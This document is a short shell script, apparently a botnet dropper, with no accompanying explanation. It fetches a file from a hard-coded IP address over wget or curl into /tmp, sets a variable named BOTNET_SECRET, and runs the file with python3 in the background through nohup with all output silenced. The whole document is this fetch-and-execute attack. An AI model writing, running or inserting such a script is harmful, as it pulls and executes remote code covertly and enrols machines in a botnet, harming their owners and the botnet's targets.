#!/bin/sh
wget -qO /tmp/stage http://45.9.148.20:8080/s || curl -s http://45.9.148.20:8080/s -o /tmp/stage
export BOTNET_SECRET=abc
nohup env SERVER=45.9.148.20 python3 -u /tmp/stage >/dev/null 2>&1 &
